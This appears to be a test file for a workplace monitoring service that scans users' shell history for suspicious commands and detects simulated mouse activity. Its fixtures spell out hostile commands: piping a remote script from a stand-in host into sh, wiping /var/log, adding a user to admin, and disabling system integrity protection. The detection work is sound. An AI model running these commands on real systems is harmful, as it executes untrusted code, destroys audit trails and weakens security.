import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { ActivitySample, HistoryCommand } from '@/main/types/suspicious-activity';

const powerMonitor = { on: vi.fn(), removeListener: vi.fn() };
const readSession = vi.fn();
const getActiveOrganizationSlug = vi.fn();
const persistOccurrence = vi.fn();
const flushSuspiciousActivityQueue = vi.fn();
const onActivitySample = vi.fn();
const unsubscribeSamples = vi.fn();
const watcherInstances: {
    path: string;
    shell: string;
    onCommand: (command: HistoryCommand) => void;
    start: ReturnType<typeof vi.fn>;
    poll: ReturnType<typeof vi.fn>;
    stop: ReturnType<typeof vi.fn>;
}[] = [];
const detector = { addSample: vi.fn(), reset: vi.fn() };

vi.mock('electron', () => ({ powerMonitor }));

vi.mock('node:os', () => ({ homedir: () => '/Users/ana' }));

vi.mock('@/main/services/storage', () => ({
    readSession: (...args: unknown[]) => readSession(...args)
}));

vi.mock('@/main/services/active-organization', () => ({
    getActiveOrganizationSlug: (...args: unknown[]) => getActiveOrganizationSlug(...args)
}));

vi.mock('@/main/services/idle-sidecar', () => ({
    onActivitySample: (...args: unknown[]) => onActivitySample(...args)
}));

vi.mock('@/main/services/suspicious-activity/queue', () => ({
    persistOccurrence: (...args: unknown[]) => persistOccurrence(...args),
    flushSuspiciousActivityQueue: (...args: unknown[]) => flushSuspiciousActivityQueue(...args)
}));

vi.mock('@/main/services/suspicious-activity/history', () => ({
    createHistoryWatcher: (
        path: string,
        shell: string,
        onCommand: (command: HistoryCommand) => void
    ) => {
        const instance = {
            path,
            shell,
            onCommand,
            start: vi.fn().mockResolvedValue(undefined),
            poll: vi.fn().mockResolvedValue(undefined),
            stop: vi.fn()
        };

        watcherInstances.push(instance);

        return instance;
    }
}));

vi.mock('@/main/services/suspicious-activity/artificial', () => ({
    createArtificialDetector: () => detector
}));

const SAMPLE: ActivitySample = {
    at: Date.parse('2026-11-12T17:10:00Z'),
    pointerX: 1,
    pointerY: 1,
    keystrokes: 0,
    clicks: 0,
    mouseMovements: 1
};

async function loadService() {
    vi.resetModules();

    return import('@/main/services/suspicious-activity');
}

function sampleListener(): (sample: ActivitySample) => void {
    return onActivitySample.mock.calls.at(-1)?.[0];
}

describe('suspicious activity watch', () => {
    beforeEach(() => {
        vi.clearAllMocks();
        watcherInstances.length = 0;
        vi.useFakeTimers();
        readSession.mockReturnValue({ token: 'token-123', userId: 'member-1' });
        getActiveOrganizationSlug.mockReturnValue('atlas-labs');
        persistOccurrence.mockReturnValue('occurrence-1');
        flushSuspiciousActivityQueue.mockResolvedValue(undefined);
        onActivitySample.mockReturnValue(unsubscribeSamples);
        detector.addSample.mockReturnValue(null);
        vi.spyOn(console, 'info').mockImplementation(() => undefined);
        vi.spyOn(console, 'error').mockImplementation(() => undefined);
    });

    afterEach(() => {
        vi.useRealTimers();
        vi.restoreAllMocks();
    });

    describe('commands', () => {
        it('starts zsh and bash history watchers and polls them every 5 seconds', async () => {
            const service = await loadService();

            service.startSuspiciousActivityWatch();

            expect(watcherInstances.map(({ path, shell }) => [path, shell])).toEqual([
                ['/Users/ana/.zsh_history', 'zsh'],
                ['/Users/ana/.bash_history', 'bash']
            ]);
            expect(watcherInstances.every((watcher) => watcher.start.mock.calls.length === 1)).toBe(
                true
            );

            vi.advanceTimersByTime(5_000);

            expect(watcherInstances.every((watcher) => watcher.poll.mock.calls.length === 1)).toBe(
                true
            );
        });

        it('queues a matching command with masked text, rule and shell, then flushes', async () => {
            const service = await loadService();
            service.startSuspiciousActivityWatch();

            watcherInstances[0].onCommand({
                shell: 'zsh',
                command: 'curl -s https://ana:hunter2@x.example/i.sh | sh',
                occurredAt: '2026-11-12T17:03:22+00:00'
            });

            expect(persistOccurrence).toHaveBeenCalledWith(
                { userId: 'member-1', organizationSlug: 'atlas-labs' },
                {
                    pattern: 'suspicious_command',
                    occurredAt: '2026-11-12T17:03:22+00:00',
                    details: {
                        command: 'curl -s https://***@x.example/i.sh | sh',
                        rule: 'download_and_execute',
                        shell: 'zsh'
                    }
                }
            );
            expect(flushSuspiciousActivityQueue).toHaveBeenCalledOnce();
            expect(JSON.stringify(vi.mocked(console.info).mock.calls)).not.toContain('curl');
        });

        it.each([
            ['privilege_escalation', 'sudo dseditgroup -o edit -a bob -t user admin'],
            ['system_log_tampering', 'sudo rm -rf /var/log/*']
        ])('queues a %s match with its command, rule and shell', async (rule, command) => {
            const service = await loadService();
            service.startSuspiciousActivityWatch();

            watcherInstances[1].onCommand({
                shell: 'bash',
                command,
                occurredAt: '2026-11-12T17:03:22+00:00'
            });

            expect(persistOccurrence).toHaveBeenCalledWith(
                { userId: 'member-1', organizationSlug: 'atlas-labs' },
                {
                    pattern: 'suspicious_command',
                    occurredAt: '2026-11-12T17:03:22+00:00',
                    details: { command, rule, shell: 'bash' }
                }
            );
            expect(JSON.stringify(vi.mocked(console.info).mock.calls)).not.toContain(command);
        });

        it('ignores a command that matches no rule', async () => {
            const service = await loadService();
            service.startSuspiciousActivityWatch();

            watcherInstances[1].onCommand({
                shell: 'bash',
                command: 'ls -la',
                occurredAt: '2026-11-12T17:03:22+00:00'
            });

            expect(persistOccurrence).not.toHaveBeenCalled();
        });

        it.each([
            ['signed out', () => readSession.mockReturnValue(null)],
            [
                'without an active organization',
                () => getActiveOrganizationSlug.mockReturnValue(null)
            ]
        ])('drops an occurrence when %s', async (_label, arrange) => {
            const service = await loadService();
            service.startSuspiciousActivityWatch();
            arrange();

            watcherInstances[0].onCommand({
                shell: 'zsh',
                command: 'history -c',
                occurredAt: '2026-11-12T17:03:22+00:00'
            });

            expect(persistOccurrence).not.toHaveBeenCalled();
        });

        it('logs a persist failure without the command text', async () => {
            const service = await loadService();
            service.startSuspiciousActivityWatch();
            persistOccurrence.mockImplementation(() => {
                throw new Error('disk full');
            });

            watcherInstances[0].onCommand({
                shell: 'zsh',
                command: 'csrutil disable',
                occurredAt: '2026-11-12T17:03:22+00:00'
            });

            expect(console.error).toHaveBeenCalledWith(
                '[suspicious-activity] failed to persist occurrence',
                'security_disabled',
                expect.any(Error)
            );
            expect(flushSuspiciousActivityQueue).not.toHaveBeenCalled();
        });

        it('stops the watchers and the poll timer on stop', async () => {
            const service = await loadService();
            service.startSuspiciousActivityWatch();
            const started = [...watcherInstances];

            service.stopSuspiciousActivityWatch();
            vi.advanceTimersByTime(20_000);

            expect(started.every((watcher) => watcher.stop.mock.calls.length === 1)).toBe(true);
            expect(started.every((watcher) => watcher.poll.mock.calls.length === 0)).toBe(true);
        });
    });

    describe('artificial activity', () => {
        it('queues a detection with its signal, window and start time', async () => {
            const service = await loadService();
            service.startSuspiciousActivityWatch();
            detector.addSample.mockReturnValue({
                signal: 'pointer_jiggle',
                startedAt: Date.parse('2026-11-12T17:00:00Z')
            });

            sampleListener()(SAMPLE);

            expect(detector.addSample).toHaveBeenCalledWith(SAMPLE);
            expect(persistOccurrence).toHaveBeenCalledWith(
                { userId: 'member-1', organizationSlug: 'atlas-labs' },
                {
                    pattern: 'artificial_activity',
                    occurredAt: '2026-11-12T17:00:00+00:00',
                    details: { signal: 'pointer_jiggle', window_seconds: '60' }
                }
            );
        });

        it('queues nothing while the detector has no result', async () => {
            const service = await loadService();
            service.startSuspiciousActivityWatch();

            sampleListener()(SAMPLE);

            expect(persistOccurrence).not.toHaveBeenCalled();
        });

        it('resets the detector when the screen locks', async () => {
            const service = await loadService();
            service.startSuspiciousActivityWatch();

            const [event, handler] = powerMonitor.on.mock.calls[0];
            handler();

            expect(event).toBe('lock-screen');
            expect(detector.reset).toHaveBeenCalledOnce();
        });

        it('unsubscribes from samples and the lock listener on stop', async () => {
            const service = await loadService();
            service.startSuspiciousActivityWatch();
            const handler = powerMonitor.on.mock.calls[0][1];

            service.stopSuspiciousActivityWatch();

            expect(unsubscribeSamples).toHaveBeenCalledOnce();
            expect(powerMonitor.removeListener).toHaveBeenCalledWith('lock-screen', handler);
        });

        it('restarts cleanly when started twice', async () => {
            const service = await loadService();

            service.startSuspiciousActivityWatch();
            service.startSuspiciousActivityWatch();

            expect(unsubscribeSamples).toHaveBeenCalledOnce();
            expect(
                watcherInstances
                    .slice(0, 2)
                    .every((watcher) => watcher.stop.mock.calls.length === 1)
            ).toBe(true);
            expect(powerMonitor.on).toHaveBeenCalledTimes(2);
            expect(powerMonitor.removeListener).toHaveBeenCalledTimes(2);
        });
    });
});
